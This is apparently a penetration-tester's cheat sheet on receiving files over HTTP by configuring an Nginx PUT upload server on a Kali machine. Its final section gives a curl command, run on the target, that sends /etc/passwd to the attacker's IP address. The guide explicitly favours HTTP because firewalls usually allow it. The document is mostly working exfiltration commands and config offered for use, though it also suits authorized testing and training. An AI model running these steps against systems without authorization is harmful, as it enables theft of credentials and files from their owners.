## Catching Files over HTTP/S (Nginx PUT Server)

### Quick Placeholder Guide
* `<UPLOAD_DIR>`: Local directory on your Kali machine where uploaded files will be saved (e.g., `/var/www/uploads/SecretUploadDirectory`).
* `<URL_PATH>`: URL endpoint path matching the folder name inside `/var/www/uploads` (e.g., `/SecretUploadDirectory/`).
* `<PORT>`: Listening port for the Nginx upload server (e.g., `9001`).
* `<KALI_IP>`: IP address of your Kali machine (e.g., `10.10.17.197`).
* `<SOURCE_FILE>`: Path of the file on the target machine you want to send to Kali (e.g., `/etc/passwd`).
* `<DEST_FILENAME>`: Name to save the uploaded file as on your Kali server (e.g., `users.txt`).

---

HTTP/HTTPS traffic is usually allowed through firewalls and can be encrypted in transit. While Python's `uploadserver` is great for quick tests, **Nginx** is safer for real engagements because it does not execute PHP scripts or show directory file lists by default.

### 1. Create the Upload Directory & Set Permissions (Run on Kali)

**Step 1: Create the folder for incoming files**
```bash
sudo mkdir -p <UPLOAD_DIR>
```

**Example:**
```bash
sudo mkdir -p /var/www/uploads/SecretUploadDirectory
```

**Step 2: Give folder ownership to `www-data` so Nginx can save files**
```bash
sudo chown -R www-data:www-data <UPLOAD_DIR>
```

**Example:**
```bash
sudo chown -R www-data:www-data /var/www/uploads/SecretUploadDirectory
```

### 2. Configure Nginx to Allow HTTP PUT Uploads (Run on Kali)

**Create `/etc/nginx/sites-available/upload.conf` with this content:**
```nginx
server {
    listen <PORT>;

    location <URL_PATH> {
        root    /var/www/uploads;
        dav_methods PUT;
    }
}
```

**Example (`/etc/nginx/sites-available/upload.conf`):**
```nginx
server {
    listen 9001;

    location /SecretUploadDirectory/ {
        root    /var/www/uploads;
        dav_methods PUT;
    }
}
```

### 3. Enable the Site & Restart Nginx (Run on Kali)

**Step 1: Link the config file to `sites-enabled`**
```bash
sudo ln -s /etc/nginx/sites-available/upload.conf /etc/nginx/sites-enabled/
```

**Step 2: Restart the Nginx service**
```bash
sudo systemctl restart nginx.service
```

### 4. Troubleshooting: Port 80 Already in Use (Run on Kali)

**Step 1: Check Nginx error logs**
```bash
tail -2 /var/log/nginx/error.log
```

**Step 2: Remove the default Nginx site using port `80`**
```bash
sudo rm /etc/nginx/sites-enabled/default
```

**Step 3: Restart Nginx again**
```bash
sudo systemctl restart nginx.service
```

### 5. Upload Files from Target Using `curl` (`PUT` Request — Run on Target)

**Command:**
```bash
curl -T <SOURCE_FILE> http://<KALI_IP>:<PORT><URL_PATH><DEST_FILENAME>
```

**Example:**
```bash
curl -T /etc/passwd [http://10.10.17.197:9001/SecretUploadDirectory/users.txt](http://10.10.17.197:9001/SecretUploadDirectory/users.txt)
```

> **Note:** Check that directory listing is off by visiting `http://<KALI_IP>:<PORT><URL_PATH>` in a browser—it should show a `403 Forbidden` or `404 Not Found` error instead of listing your saved files.
